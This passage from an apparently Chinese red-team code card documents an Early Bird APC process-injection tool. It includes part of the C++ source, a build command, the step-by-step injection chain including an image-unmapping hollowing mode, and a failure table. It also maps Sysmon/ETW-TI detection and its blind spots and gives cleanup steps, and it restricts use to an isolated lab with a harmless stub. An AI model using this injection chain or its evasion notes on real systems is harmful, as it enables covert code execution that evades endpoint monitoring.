    std::wstring wcfg;
    if (!utf8_to_wide(cfg, wcfg)) { emit_log("ERROR", "fatal", 1,
        "config path invalid UTF-8 or too long", "E_ARG: config path"); return 1; }
    JsonConfig jcfg;
    if (int rc = load_json_config(wide_to_utf8(wcfg.c_str()), explicit_cfg, jcfg)) return rc;
    if (jcfg.unknown_count > 0) emit_log("WARN", "config.unknown", 0,
        "config: " + std::to_string(jcfg.unknown_count) + " unknown field(s) ignored");

    // 四层合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏。
    // <PAYLOAD_PATH> 按清单行命名，映射到 D02 的 payload_pe/CSKF_PAYLOAD_PE，并兼容 payload_path。
    const std::string env_payload = env_or("CSKF_PAYLOAD_PE", "CSKF_PAYLOAD_PATH");
    const std::string env_shellcode = env_or("CSKF_SHELLCODE_FILE");
    const std::string env_level = env_or("CSKF_LOG_LEVEL");
    const std::string payload = opt.has_payload ? opt.payload : (!env_payload.empty() ? env_payload :
        (jcfg.has_payload ? jcfg.payload : CSKF_PAYLOAD_PE_DEFAULT));
    const std::string shellcode = opt.has_shellcode ? opt.shellcode : (!env_shellcode.empty() ? env_shellcode :
        (jcfg.has_shellcode ? jcfg.shellcode : CSKF_SHELLCODE_FILE_DEFAULT));
    const std::string log_level = opt.has_log_level ? opt.log_level : (!env_level.empty() ? env_level :
        (jcfg.has_log_level ? jcfg.log_level : CSKF_LOG_LEVEL_DEFAULT));
    if (payload.empty() || shellcode.empty() || !utf8_valid(payload) || !utf8_valid(shellcode) ||
        payload.size() > kMaxPathChars || shellcode.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "payload/shellcode path empty, invalid UTF-8 or >260", "E_ARG: path"); return 1; }
    if (level_value(log_level.c_str()) < 0) {
        emit_log("ERROR", "fatal", 1, "log_level must be DEBUG, INFO, WARN or ERROR", "E_ARG: log_level"); return 1; }
    g_log_level = level_value(log_level.c_str());
    emit_log("INFO", "config.loaded", 0, "config loaded: mode=" + opt.mode + " apc=" + opt.apc +
             " wait_ms=" + std::to_string(opt.wait_ms) + " log_level=" + log_level + " payload=" + payload);

    std::wstring wpayload, wshellcode;
    if (!utf8_to_wide(payload, wpayload) || !utf8_to_wide(shellcode, wshellcode)) {
        emit_log("ERROR", "fatal", 1, "path conversion to UTF-16 failed", "E_ARG: path"); return 1; }
    std::vector<std::uint8_t> pe_bytes, stub_bytes;
    if (int rc = read_limited_file(wpayload, kMaxPayloadBytes, pe_bytes, "payload_pe")) return rc;
    if (!pe_is_x64(pe_bytes)) { emit_log("ERROR", "fatal", 3,
        "payload is not a PE32+ x64 image (MZ/PE/0x8664/0x20B)", "E_VERIFY: PE architecture"); return 3; }
    emit_log("INFO", "payload.loaded", 0, "payload PE verified: x64 PE32+", "", static_cast<long long>(pe_bytes.size()));
    if (int rc = read_limited_file(wshellcode, kMaxShellcodeBytes, stub_bytes, "shellcode")) return rc;
    emit_log("INFO", "shellcode.loaded", 0, "harmless stub loaded", "", static_cast<long long>(stub_bytes.size()));

    if (opt.selftest) return run_selftest(opt, wpayload, pe_bytes, stub_bytes);
    try { return run_inject(opt, wpayload, stub_bytes); }
    catch (const std::exception& e) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2;
    }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机运行；`<PAYLOAD_PATH>` 必须是自备无害 PE32+ x64 测试程序，`<SHELLCODE_FILE>` 必须是自备无害桩（如 `31 C0 C3`）；默认 `--mode alloc` 不改原映像，`--mode unmap` 会解除原映像且不可回滚；不得对既有第三方进程、系统关键进程或生产主机运行，不得把真实 C2 载荷写入 `<SHELLCODE_FILE>`。
检测/噪声：一次运行会产生 Sysmon 1（挂起创建子进程）与 4688；纯 APC 链不调用 `CreateRemoteThread`，Sysmon 8 通常不触发，`--mode unmap` 可能触发 Sysmon 25；跨进程内存分配、写入、APC 排队依赖 ETW-TI 或 EDR 钩子观测，Sysmon 10 通常不产生（句柄来自 `CreateProcessW` 而非 `OpenProcess`）。具体字段见「对应检测观测」。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 EarlyBird注入.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `EarlyBird注入.exe`，编译产物不提交；源码也可先只运行 `--selftest` 验证配置与文件检查，不创建子进程）。

## 预期行为与失败分支

正常链路：`parse_cli` 与四层配置合并 → 读取并校验 `<PAYLOAD_PATH>`（MZ/PE/x64/PE32+，≤64 MiB）与 `<SHELLCODE_FILE>`（1 B–16 MiB）→ `CreateProcessW(CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT)` 创建挂起子进程（`process.created`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 返回 `0x30` 字节且 `PebBaseAddress` 非空（`peb.ok`）→ `NtReadVirtualMemory(PebBaseAddress + 0x10)` 读回 8 字节页对齐 `ImageBaseAddress`（`imagebase.ok`）→ `--mode alloc` 时 `VirtualAllocEx` 分配 `PAGE_READWRITE`，`--mode unmap` 时先 `NtUnmapViewOfSection` 再在原基址分配 → `WriteProcessMemory` 写入全部桩字节并核对长度（`write.ok`）→ `VirtualProtectEx(PAGE_EXECUTE_READ)`（`protect.ok`）→ `FlushInstructionCache` → `QueueUserAPC` 或 `NtQueueApcThread` 在 `ResumeThread` 之前入队（`apc.queued`）→ `ResumeThread` 返回 1（`thread.resumed`）→ `WaitForSingleObject(hProcess, wait_ms)` 返回 `WAIT_OBJECT_0`，读取子进程退出码（`child.exited`）→ `ChildGuard` 关闭线程与进程句柄，程序退出 0。3 字节 `31 C0 C3` 桩执行后返回，ntdll 继续初始化并运行 `<PAYLOAD_PATH>` 入口点；子进程退出码由自备测试程序决定，非 0 只记 `WARN`，不改变注入链成功判定。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 参数未知、缺值、`--mode`/`--apc` 非法、`--wait-ms` 越界或非十进制 | 配置阶段拒绝；不创建子进程 | 1 | `E_ARG`（`fatal`） |
| `--config` 显式指定但不存在或不可读 | 按 D02 第 3.2 节记 `E_ARG`，不创建子进程 | 1 | `E_ARG`（`config.load`） |
| 默认 `./cskf.json` 不存在 | 跳过 JSON 层，用环境变量与编译宏继续 | — | 无错误 |
| JSON 空文件、>1 MiB、UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象或尾部有多余内容 | 严格解析器拒绝，不创建子进程 | 3 | `E_JSON`（`config.load`） |
| JSON 已知字段类型不符（如 `shellcode_file` 是数字）或 `payload_pe`/`payload_path` 同时出现 | 不创建子进程 | 3 | `E_VERIFY`（`config.load`） |
| 未知 JSON 字段 | 忽略并按 JSON 语法跳过其值，只记一次计数告警，不打印字段值 | 0 | `WARN`（`config.unknown`） |
| `<PAYLOAD_PATH>` 或 `<SHELLCODE_FILE>` 不存在 | 读文件前未创建子进程 | 1 | `E_NOT_FOUND`（`fatal`） |
| 路径为空、非法 UTF-8 或超过 260 字符；`log_level` 非枚举 | 校验阶段拒绝，不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 文件读取被拒（`ERROR_ACCESS_DENIED`） | 未创建子进程 | 4 | `E_PERM`（`fatal`） |
| `<PAYLOAD_PATH>` 不是 MZ/PE、机器类型非 `0x8664` 或非 PE32+ 魔数 `0x20B` | 静态头校验拒绝；挡住 WOW64/32 位目标 | 3 | `E_VERIFY`（`fatal`） |
| `<SHELLCODE_FILE>` 为空或超过 16 MiB；`<PAYLOAD_PATH>` 超过 64 MiB | 按 `GetFileSizeEx` 结果直接拒绝 | 3 | `E_VERIFY`（`fatal`） |
| `CreateProcessW` 失败：`ERROR_FILE_NOT_FOUND`、`ERROR_PATH_NOT_FOUND`、`ERROR_INVALID_PARAMETER` | 未创建子进程 | 1 | `E_NOT_FOUND`/`E_ARG`（`process.create_fail`） |
| `CreateProcessW` 失败：`ERROR_ACCESS_DENIED` | 未创建子进程 | 4 | `E_PERM`（`process.create_fail`） |
| `NtQueryInformationProcess` 返回 `STATUS_ACCESS_DENIED`(`0xC0000022`) 或其他错误 NTSTATUS | `ChildGuard` 终止挂起子进程并关闭句柄 | 4 或 2 | `E_PERM`/`E_INTERNAL`（`pbi.fail`） |
| `ReturnLength != 0x30` 或 `PebBaseAddress == NULL` | 视作结构体偏移与目标版本不符，终止挂起子进程 | 3 | `E_VERIFY`（`pbi.fail`） |
| `NtReadVirtualMemory(PEB+0x10)` 失败、短读、`ImageBaseAddress` 为空或非页对齐 | 终止挂起子进程 | 3/4/2 | 按 NTSTATUS 归类（`peb.fail`） |
| `NtUnmapViewOfSection` 失败（仅 `--mode unmap`） | 原映像仍在，终止挂起子进程；不降级为 `alloc` | 4 或 2 | `E_PERM`/`E_INTERNAL`（`unmap.fail`） |
| `VirtualAllocEx` 失败：`ERROR_ACCESS_DENIED` | 终止挂起子进程 | 4 | `E_PERM`（`alloc.fail`） |
| `VirtualAllocEx` 失败：其他错误；或 `--mode unmap` 返回地址不等于原 `ImageBaseAddress` | 终止挂起子进程；`unmap` 分支不可回滚 | 2 或 3 | `E_INTERNAL`/`E_VERIFY`（`alloc.fail`） |
| `WriteProcessMemory` 失败或 `written < payload_bytes`（短写） | 终止挂起子进程，不入队 APC、不恢复线程 | 4/2/3 | `E_PERM`/`E_INTERNAL`/`E_VERIFY`（`write.fail`） |
| `VirtualProtectEx(PAGE_EXECUTE_READ)` 失败 | 页保持 `PAGE_READWRITE`，终止挂起子进程，不入队 APC | 4 或 2 | `E_PERM`/`E_INTERNAL`（`protect.fail`） |
| `FlushInstructionCache` 失败 | 仅记 `WARN`，继续排队 APC | 0 | `WARN`（`flush.warn`） |
| `QueueUserAPC` 或 `NtQueueApcThread` 失败（含线程正在终止返回 `ERROR_GEN_FAILURE`(31)） | 子进程仍挂起，`ChildGuard` 调 `TerminateProcess` 确保无残留；不调用 `ResumeThread` | 4 或 2 | `E_PERM`/`E_INTERNAL`（`apc.fail`） |
| `ResumeThread` 返回 `(DWORD)-1` | 子进程仍挂起，`ChildGuard` 终止子进程 | 4 或 2 | `E_PERM`/`E_INTERNAL`（`thread.resume_fail`） |
| `ResumeThread` 返回值不是 1（0 或 >1） | 记 `WARN`（可能被外部挂起），继续等待；超时后仍终止子进程 | 0 或 2 | `WARN`（`thread.resumed`） |
| `WaitForSingleObject` 返回 `WAIT_TIMEOUT` 或 `WAIT_FAILED` | 主动 `TerminateProcess` 结束自建子进程并等待 2 秒确认，然后关闭句柄退出 | 2 | `E_TIMEOUT`/`E_INTERNAL`（`child.wait`、`child.terminated`） |
| 子进程在非零退出码下结束（常见于 `--mode unmap` 解映射后入口点异常） | `child.exited` 记 `WARN` 与退出码；注入链已成功，返回 0；子进程已终止无需额外清理 | 0 | `E_OK`（`WARN`） |
| `--selftest` | 只完成配置合并、PE 头与桩长度检查及 JSON 日志行自检；不创建子进程、不调用 NT API | 0 | `selftest.begin`/`selftest.log`/`selftest.ok` |
| 未捕获 C++ 异常 | `catch` 记 `fatal`，`ChildGuard` 析构终止可能仍在挂起的子进程并关句柄 | 2 | `E_INTERNAL`（`fatal`） |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与文档核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接材料：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)（含 Early Bird / 线程劫持对照行）、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)（第 4 节 EarlyBird 与 `T1055.004.yaml`、第 3 节 `T1055.012`）、[Sigma 规则 README](../../../Sigma规则/README.md)、[Windows 审计证据 README](../../../Windows审计证据/README.md)、[EDR 对抗与终端监控 README](../../../EDR对抗与终端监控/README.md)。

- **Sysmon 事件 ID 1（ProcessCreate）**：字段含 `ProcessId`、`ParentProcessId`、`Image`、`ParentImage`、`CommandLine`、`CurrentDirectory`、`Hashes`、`User` 等；本卡创建 `<PAYLOAD_PATH>` 时产生，`ParentImage` 为本卡程序、`CommandLine` 含被创建的自备测试程序路径。**事件 1 看不出 `CREATE_SUSPENDED` 标志**，只能与后续内存/APC 遥测做时间关联；库内 `进程注入家族：检测映射` 也指出 4688 对挂起创建不可见。
- **Windows 安全日志 4688（Process Creation）**：字段含 `Creator Process ID`、`New Process ID`、`New Process Name`、`Process Command Line`、`Token Elevation Type`；与 Sysmon 1 同样只证明父-子创建关系，需启用「Include command line in process creation events」才有命令行。单凭 4688 无法区分本卡与正常进程启动。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 10（ProcessAccess）**：交接清单行列出 Sysmon 1/8/25，需按实际调用链写清边界。本卡使用 APC 排队，**不调用 `CreateRemoteThread`，事件 8 通常不产生**（仅当变体改用远程线程执行时才出现，字段 `StartAddress`、`StartModule`、`StartFunction` 中后两者为推断值）；本卡也不调用 `OpenProcess`，进程与线程句柄直接来自 `CreateProcessW`，因此**事件 10 通常不产生**。若改为打开既有进程或引入外部扫描器，事件 10 的 `GrantedAccess` 才会出现 `PROCESS_VM_WRITE`(0x20)/`PROCESS_VM_OPERATION`(0x8)/`PROCESS_QUERY_INFORMATION`(0x400) 等组合。
- **Sysmon 事件 ID 25（ProcessTampering）**：检测映像替换，典型判读字符串为 `Image is replaced` / `File is locked` / `Image is locked`（见库内 `进程注入家族：检测映射` 第 31 行）。`--mode alloc` 不解除原映像，通常不触发；`--mode unmap` 调用 `NtUnmapViewOfSection` 后在原基址重新分配私有页，可能命中事件 25。事件 25 是否在该分支稳定触发取决于 Sysmon 版本与配置，需靶场回填。
- **映像基址与磁盘文件不一致**：`--mode unmap` 下，PEB `ImageBaseAddress` 仍指向原基址，但 `VirtualQueryEx` 显示该处为 `MEM_PRIVATE`（先 `PAGE_READWRITE`、后 `PAGE_EXECUTE_READ`）而非 `MEM_IMAGE`，主模块不在 PEB 加载器模块列表中，与磁盘 `<PAYLOAD_PATH>` 的节内容不一致；这与 Process Hollowing 判读一致。`--mode alloc` 下基址处仍是原映像且**与磁盘文件一致**，桩位于另一处 `MEM_PRIVATE` 可执行页，不能用「基址不一致」判定，应改查「无映像可执行页」与主线程 APC/调用链。两种分支都不产生以桩为 `ImageLoaded` 的 Sysmon 7 事件（桩不经加载器映射为映像）。
- **进程创建后立即远程写入**：本卡在 `CreateProcessW` 后极短时间窗内完成 `NtReadVirtualMemory`、`VirtualAllocEx`/`NtUnmapViewOfSection`、`WriteProcessMemory`、`VirtualProtectEx`、`NtQueueApcThread`/`QueueUserAPC`、`ResumeThread`。Sysmon 标准事件**没有单独的跨进程内存写入事件**；该链条主要依赖 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）的 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`、`NtUnmapViewOfSection`、`NtQueueApcThread`、`NtResumeThread` 等内核可见遥测，或具备用户态 API 钩子/内核回调的 EDR。ETW-TI 需要专用消费者与相应许可，普通 ETW 会话默认收不到；具体 provider/guid 与规则编号：**写卡时回填**（靶场按 D15/D16 采集后核对）。
- **主线程 APC 排队与入口点前执行**：`QueueUserAPC` 不单独产生 Sysmon 事件；具备 ETW-TI 或 EDR 钩子的环境可关联 `NtQueueApcThread`（目标为主线程 TID）在 `NtResumeThread` 之前出现，且 APC 例程地址落在刚写入的私有可执行页内。单纯从子进程主线程调用栈看，APC 分发栈位于 ntdll 初始化阶段、尚未出现 `<PAYLOAD_PATH>` 的入口帧；该判读依赖采集时刻与符号，尚未在本卡核对具体栈帧字段：**写卡时回填**。
- **本程序自产日志与进程创建**：工具自身启动若有 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--shellcode`、`--mode`、`--apc`、`--wait-ms` 等参数；`stderr` 日志的 `process.created`、`imagebase.ok`、`alloc.ok`、`write.ok`、`protect.ok`、`apc.queued`、`thread.resumed`、`child.exited` 可与主机遥测按 PID/TID 与时间顺序对照（日志在 `stderr`，不进入子进程）。
- **ATT&CK 回填**：主链归入 `T1055.004`（Asynchronous Procedure Call，APC 注入），库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 4 节将 EarlyBird 示例归于 `T1055.004`；`--mode unmap` 分支因解除原映像、写入后基址与磁盘不一致，可对照 `T1055.012`（Process Hollowing，同文第 3 节）；基类 `T1055`（Process Injection）。**不勾选 `T1055.003`**：该子技术是挂起并改写既有线程上下文（线程执行劫持），本卡未调用 `SetThreadContext` 改写 `RIP`，仅依赖 APC 队列与 `NtTestAlert` 时序。库内 D15/D16 对应映射条目与 Sigma 规则名：**写卡时回填**。

## 清理与回滚

- 子进程残留处理：程序在 `CreateProcessW` 成功后即建立 `ChildGuard`，任何失败、超时或 C++ 异常退出前都对未确认正常退出的自建子进程调用 `TerminateProcess(hProcess, 1)` 并等待 2 秒确认；`--selftest` 与参数/配置/文件校验失败根本不创建子进程。若本卡工具被调试器或任务管理器强行终止，已在挂起状态的子进程不会自动退出，应按 `Get-Process` 核对本卡创建的 PID 后用 `Stop-Process -Id <子进程PID> -Force` 或 `taskkill /PID <子进程PID> /F` **只结束该自建 PID**，不按映像名批量结束系统进程；结束后其地址空间（含私有可执行页与未投递 APC）由系统回收。
- 不可原地回滚的分支：`--mode unmap` 已调用 `NtUnmapViewOfSection` 后无法恢复原映像映射，也不应对仍在运行或挂起的线程调用 `VirtualFreeEx`；本卡选择终止自建子进程，不尝试「还原原映像」。如需重测，重新运行 `--mode alloc` 或重启隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离机上的自备 `<PAYLOAD_PATH>` 测试程序、`<SHELLCODE_FILE>` 桩文件、`EarlyBird注入.exe` 与 `.obj`、临时 `cskf.json`、重定向的 `stderr` 日志文件与临时测试脚本；确认工作目录与仓库中只保留本卡 Markdown，没有二进制、日志与测试脚本。
- 清理环境变量与配置：本卡涉及的 `CSKF_PAYLOAD_PE`、`CSKF_PAYLOAD_PATH`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在隔离靶场当前 shell 临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_PAYLOAD_PE CSKF_PAYLOAD_PATH CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测与快照：若为采集事件临时调整过 Sysmon 配置或开启过 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>`）或恢复快照，删除采集到的 evtx 副本与转储文件；恢复后核对任务管理器/`Get-Process` 无本卡工具与挂起子进程、测试目录不存在、环境变量为空、Sysmon 配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-18 需求行（调用链、前提与占位符、检测观测要求）。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-18 行（本次按限制只写卡文件，未改 README 与交接表）。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：Early Bird/线程劫持对照行、Sysmon 事件号与盲区。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：Sysmon 字段、EarlyBird 与 T1055.004/012/003 对照、规则方向。

### 官方文档与标准（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| QueueUserAPC function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc> | 在线文档（Windows XP+，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| CreateProcessW function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 在线文档（Windows XP+，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Process Creation Flags (WinBase.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-creation-flags> | 在线文档（`CREATE_SUSPENDED`=0x4、`CREATE_UNICODE_ENVIRONMENT`=0x400，核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| ResumeThread function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-resumethread> | 在线文档（核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Sysmon events / Sysmon 下载页 | Microsoft / Sysinternals | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | Sysmon v15.31（2026-12-15，见库内已核对记录）；事件 1/8/10/25 | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| Windows SDK Downloads / Archive | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads-archive> | 基线 10.0.22621（D02 第 8 节） | 2026-12-22 | 项目补写，MIT（原页版权归发布方） |
| MITRE ATT&CK：T1055 / T1055.004 / T1055.012 / T1055.003 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/004/> ；<https://attack.mitre.org/techniques/T1055/012/> ；<https://attack.mitre.org/techniques/T1055/003/> | 在线条目（核对 2026-12-22） | 2026-12-22 | 项目补写，MIT（原站条款归发布方） |
| NtQueueApcThread（原生 API 原型与 3 参数约定） | NtDoc（社区文档） | <http://ntdocs.eeacks.cc/ntqueueapcthread> | 在线页面（2026-12-22 查阅；Microsoft Learn 未提供该函数的公开文档页） | 2026-12-22 | 项目补写，MIT（原站许可未核实） |

未能在官方文档中取得稳定结论的事项：`PROCESS_BASIC_INFORMATION` 与 PEB 的 x64 偏移以 Windows 10/11 x64 通行结构为准，需在目标版本用 WinDbg `dt`/`!peb` 核对；`NtQueueApcThread`、`NtUnmapViewOfSection`、`NtQueryInformationProcess`、`NtReadVirtualMemory` 的具体 `NTSTATUS` 取值与 Sysmon 25、`NtQueueApcThread` 遥测字段未在隔离靶场实测，按「写卡时回填」处理；`<PAYLOAD_PATH>` 按交接清单行命名并映射到 D02 第 2.4 节的 `<PAYLOAD_PE>`，尚未在 D02 第 2 节与 D18 术语表登记，需维护者同步。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、URL、WinDbg 命令、MITRE ATT&CK 编号与社区文档地址归各自发布方所有，仅作出处标注与事实核对；第三方文档的完整内容与使用条款以对应 URL 为准。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
